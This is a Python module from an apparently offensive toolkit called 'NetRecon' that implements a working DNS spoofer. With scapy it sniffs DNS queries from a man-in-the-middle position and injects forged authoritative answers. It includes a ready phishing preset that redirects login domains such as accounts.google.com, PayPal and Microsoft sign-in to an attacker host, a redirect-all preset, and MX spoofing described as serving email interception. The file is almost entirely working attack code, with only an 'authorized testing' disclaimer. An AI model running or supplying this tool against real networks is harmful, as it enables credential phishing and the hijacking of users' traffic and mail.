"""
NetRecon — DNS Spoofer
Intercepts DNS queries on the network and injects crafted responses,
redirecting domain lookups to attacker-controlled IPs.

How it works (simple explanation)
-----------------------------------
When your computer wants to visit "facebook.com", it first asks a
DNS server: "What is the IP address for facebook.com?"

We sit between the victim and the DNS server (via ARP poisoning).
When we see a DNS query for "facebook.com", we instantly send back
a fake answer: "facebook.com = 192.168.1.100" (our attacker machine).
The victim then connects to OUR server instead of the real one.

Supports:
  • Exact and wildcard domain matching (*.google.com)
  • A, MX, NS record spoofing
  • Transparent forwarding for non-matching queries
  • Built-in presets: phishing, sinkhole, redirect-all
  • JSON/YAML rules file import

⚠  Requires MITM position (ARP poisoning must be active).
⚠  Authorized testing only.
"""

from __future__ import annotations

import atexit
import fnmatch
import json
import re
import socket
import threading
import time
from pathlib import Path
from typing import Callable, Optional


# ─────────────────────────────────────────────────────────────────────────────
# Built-in presets
# ─────────────────────────────────────────────────────────────────────────────

# Common social/login sites targeted in phishing demonstrations
_PHISHING_DOMAINS = [
    "facebook.com", "www.facebook.com", "login.facebook.com",
    "google.com", "www.google.com", "accounts.google.com",
    "instagram.com", "www.instagram.com",
    "twitter.com", "www.twitter.com", "x.com",
    "linkedin.com", "www.linkedin.com",
    "apple.com", "appleid.apple.com",
    "microsoft.com", "login.microsoftonline.com",
    "paypal.com", "www.paypal.com",
    "amazon.com", "www.amazon.com",
    "netflix.com", "www.netflix.com",
    "github.com",
]

# Known malware C2 / botnet domains — redirect to loopback (sinkhole)
_SINKHOLE_DOMAINS = [
    "malware-c2.ru", "botnet-cc.biz", "trojan-drop.pw",
    "emotet-c2.net", "trickbot.cc", "cobaltstrike.xyz",
]

# Default TTL for spoofed records (seconds)
_DEFAULT_TTL = 300


def build_phishing_preset(portal_ip: str) -> dict:
    """Return a spoof_map redirecting all major login sites to ``portal_ip``."""
    return {d: portal_ip for d in _PHISHING_DOMAINS}


def build_sinkhole_preset() -> dict:
    """Return a spoof_map routing known C2 domains to 127.0.0.1."""
    return {d: "127.0.0.1" for d in _SINKHOLE_DOMAINS}


def build_redirect_all_preset(portal_ip: str) -> dict:
    """Return a wildcard rule that redirects ALL domains to ``portal_ip``."""
    return {"*": portal_ip}


def load_rules_file(path: str) -> tuple[dict, str]:
    """Load DNS spoof rules from a JSON or YAML file.

    JSON format::

        {
          "rules": [
            {"domain": "facebook.com", "ip": "192.168.1.100", "ttl": 300},
            {"domain": "*.google.com", "ip": "192.168.1.100"}
          ],
          "upstream_dns": "8.8.8.8"
        }

    Args:
        path: Path to the rules file (.json or .yaml/.yml).

    Returns:
        ``(spoof_map, upstream_dns)`` tuple.

    Raises:
        ValueError: If the file format is unrecognized or invalid.
    """
    p = Path(path)
    if not p.exists():
        raise FileNotFoundError(f"Rules file not found: {path}")

    if p.suffix in (".yaml", ".yml"):
        try:
            import yaml  # type: ignore
            data = yaml.safe_load(p.read_text())
        except ImportError:
            raise ImportError("PyYAML required for YAML rules: pip install pyyaml")
    else:
        data = json.loads(p.read_text())

    rules = data.get("rules", [])
    upstream = data.get("upstream_dns", "8.8.8.8")
    spoof_map = {}
    for r in rules:
        domain = r.get("domain", "").strip().lower().rstrip(".")
        ip     = r.get("ip", "")
        ttl    = int(r.get("ttl", _DEFAULT_TTL))
        if domain and ip:
            spoof_map[domain] = ip
    return spoof_map, upstream


# ─────────────────────────────────────────────────────────────────────────────
# DNSSpoofer
# ─────────────────────────────────────────────────────────────────────────────

class DNSSpoofer:
    """DNS query interceptor that injects spoofed responses.

    Usage::

        spoofer = DNSSpoofer(
            interface="eth0",
            spoof_map={"facebook.com": "192.168.1.100"},
            upstream_dns="8.8.8.8",
        )
        spoofer.start()              # non-blocking (AsyncSniffer)
        time.sleep(60)
        spoofer.stop()

    The sniffer calls ``on_spoof(entry)`` for each spoofed query::

        entry = {
            "timestamp": "21:15:32",
            "src_ip":    "192.168.1.5",
            "domain":    "facebook.com",
            "spoofed_ip": "192.168.1.100",
            "record":    "A",
        }

    Args:
        interface:    Network interface (must be in MITM position).
        spoof_map:    ``{domain: ip}`` — exact names or wildcards (``"*.google.com"``).
        upstream_dns: DNS server to forward non-matching queries to.
        ttl:          TTL for injected records.
        on_spoof:     Optional callback fired on each successful spoof.
        spoof_mx:     Also inject MX records for email interception.
        spoof_ns:     Also inject NS records.
    """

    def __init__(
        self,
        interface:    str = "eth0",
        spoof_map:    Optional[dict] = None,
        upstream_dns: str = "8.8.8.8",
        ttl:          int = _DEFAULT_TTL,
        on_spoof:     Optional[Callable[[dict], None]] = None,
        spoof_mx:     bool = False,
        spoof_ns:     bool = False,
    ):
        self.interface    = interface
        self._rules:      dict[str, str] = {}   # domain → ip  (normalised)
        self.upstream_dns = upstream_dns
        self.ttl          = ttl
        self.on_spoof     = on_spoof
        self.spoof_mx     = spoof_mx
        self.spoof_ns     = spoof_ns

        self._lock         = threading.Lock()
        self._sniffer      = None
        self._running      = False
        self._log: list[dict] = []   # spoof event log

        # Counters
        self._total_queries  = 0
        self._total_spoofed  = 0
        self._total_forwarded = 0

        if spoof_map:
            for domain, ip in spoof_map.items():
                self.add_rule(domain, ip)

        atexit.register(self.stop)

    # ── Rule management ───────────────────────────────────────────────────────

    def add_rule(self, domain: str, redirect_ip: str) -> None:
        """Add or update a DNS spoof rule.

        Args:
            domain:      Exact hostname or wildcard (``"*.example.com"`` or ``"*"``).
            redirect_ip: IP address to return for matching queries.

        Example::

            spoofer.add_rule("facebook.com", "192.168.1.100")
            spoofer.add_rule("*.google.com", "192.168.1.100")
            spoofer.add_rule("*", "192.168.1.100")   # catch-all
        """
        key = domain.strip().lower().rstrip(".")
        with self._lock:
            self._rules[key] = redirect_ip

    def remove_rule(self, domain: str) -> bool:
        """Remove a spoof rule.

        Args:
            domain: The domain key to remove.

        Returns:
            ``True`` if the rule existed and was removed.
        """
        key = domain.strip().lower().rstrip(".")
        with self._lock:
            if key in self._rules:
                del self._rules[key]
                return True
        return False

    def get_rules(self) -> dict:
        """Return a copy of the current rule map."""
        with self._lock:
            return dict(self._rules)

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin sniffing DNS queries in a background thread."""
        from scapy.all import AsyncSniffer
        self._running = True
        self._sniffer = AsyncSniffer(
            iface=self.interface,
            filter="udp port 53",
            prn=self._handle_pkt,
            store=False,
        )
        self._sniffer.start()

    def stop(self) -> None:
        """Stop sniffing."""
        self._running = False
        if self._sniffer and self._sniffer.running:
            try:
                self._sniffer.stop()
            except Exception:
                pass

    def is_running(self) -> bool:
        return bool(self._sniffer and self._sniffer.running)

    # ── Query API ─────────────────────────────────────────────────────────────

    def get_log(self) -> list[dict]:
        return list(self._log)

    def stats(self) -> dict:
        return {
            "total_queries":   self._total_queries,
            "total_spoofed":   self._total_spoofed,
            "total_forwarded": self._total_forwarded,
            "rules":           len(self._rules),
        }

    # ── Packet handler ────────────────────────────────────────────────────────

    def _handle_pkt(self, pkt) -> None:
        """Process each captured DNS packet."""
        try:
            from scapy.all import IP, UDP, DNS, DNSQR
            if not (pkt.haslayer(IP) and pkt.haslayer(DNS)):
                return
            dns = pkt[DNS]
            if dns.qr != 0 or not dns.qd:      # Only process queries (qr=0)
                return
            self._total_queries += 1

            qname_raw = dns.qd.qname
            qtype     = dns.qd.qtype            # 1=A, 15=MX, 2=NS, 28=AAAA
            qname = qname_raw.decode("utf-8", errors="ignore").rstrip(".")
            src_ip = pkt[IP].src

            # Determine if we should spoof
            spoof_ip = self._match_rule(qname)

            if spoof_ip:
                self._inject_response(pkt, qname_raw, qname, qtype, spoof_ip, src_ip)
                self._total_spoofed += 1
            else:
                # Forward to real upstream DNS transparently
                self._forward_query(pkt)
                self._total_forwarded += 1

        except Exception:
            pass

    def _match_rule(self, qname: str) -> Optional[str]:
        """Check if ``qname`` matches any spoof rule.

        Matching order:
          1. Exact match: ``"facebook.com"``
          2. Wildcard:    ``"*.facebook.com"``
          3. Catch-all:   ``"*"``

        Returns the redirect IP if matched, else ``None``.
        """
        q = qname.lower().rstrip(".")
        with self._lock:
            rules = dict(self._rules)

        # 1. Exact match
        if q in rules:
            return rules[q]

        # 2. Wildcard subdomain matching — iterate rules that start with "*."
        for pattern, ip in rules.items():
            if pattern.startswith("*."):
                suffix = pattern[2:]  # strip "*."
                if q == suffix or q.endswith("." + suffix):
                    return ip
            elif pattern == "*":      # catch-all
                return ip
            elif fnmatch.fnmatch(q, pattern):
                return ip

        return None

    def _inject_response(self, pkt, qname_raw: bytes, qname: str,
                         qtype: int, spoof_ip: str, src_ip: str) -> None:
        """Craft and send a spoofed DNS answer."""
        from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

        ts = time.strftime("%H:%M:%S")
        record_type = "A"

        answers = [
            DNSRR(rrname=qname_raw, type="A", ttl=self.ttl, rdata=spoof_ip)
        ]

        # Optionally spoof MX (type 15) and NS (type 2) as well
        if self.spoof_mx and qtype in (15, 1):
            answers.append(
                DNSRR(rrname=qname_raw, type="MX", ttl=self.ttl,
                      rdata=f"mail.{spoof_ip}.", mrdata=10)
            )
            record_type = "A+MX"
        if self.spoof_ns and qtype in (2, 1):
            answers.append(
                DNSRR(rrname=qname_raw, type="NS", ttl=self.ttl,
                      rdata=f"ns1.{spoof_ip}.")
            )

        response = (
            IP(src=pkt[IP].dst, dst=src_ip)
            / UDP(sport=53, dport=pkt[UDP].sport)
            / DNS(
                id=pkt[DNS].id,
                qr=1,    # response
                aa=1,    # authoritative
                ra=1,    # recursion available
                qd=pkt[DNS].qd,
                an=answers[0] if len(answers) == 1 else self._chain_rrs(answers),
                ancount=len(answers),
            )
        )
        send(response, verbose=False, iface=self.interface)

        entry = {
            "timestamp":  ts,
            "src_ip":     src_ip,
            "domain":     qname,
            "spoofed_ip": spoof_ip,
            "record":     record_type,
        }
        self._log.append(entry)
        if len(self._log) > 500:
            self._log.pop(0)

        if self.on_spoof:
            try:
                self.on_spoof(entry)
            except Exception:
                pass

    @staticmethod
    def _chain_rrs(rrs: list) -> object:
        """Chain multiple DNSRR records together (Scapy linked list)."""
        root = rrs[0]
        cur = root
        for rr in rrs[1:]:
            cur.payload = rr
            cur = rr
        return root

    def _forward_query(self, pkt) -> None:
        """Forward unmatched DNS query to upstream DNS and relay the response.

        Runs in a short-lived daemon thread to avoid blocking the sniffer.
        """
        def _relay():
            try:
                from scapy.all import IP, UDP, DNS, send, sr1
                # Build a clean query to send upstream
                query = (
                    IP(dst=self.upstream_dns)
                    / UDP(dport=53)
                    / DNS(rd=1, qd=pkt[DNS].qd)
                )
                resp = sr1(query, timeout=3, verbose=False)
                if resp and resp.haslayer(DNS):
                    # Relay response back to original requester
                    relay = (
                        IP(src=pkt[IP].dst, dst=pkt[IP].src)
                        / UDP(sport=53, dport=pkt[UDP].sport)
                        / resp[DNS]
                    )
                    relay[DNS].id = pkt[DNS].id
                    send(relay, verbose=False, iface=self.interface)
            except Exception:
                pass

        threading.Thread(target=_relay, daemon=True).start()
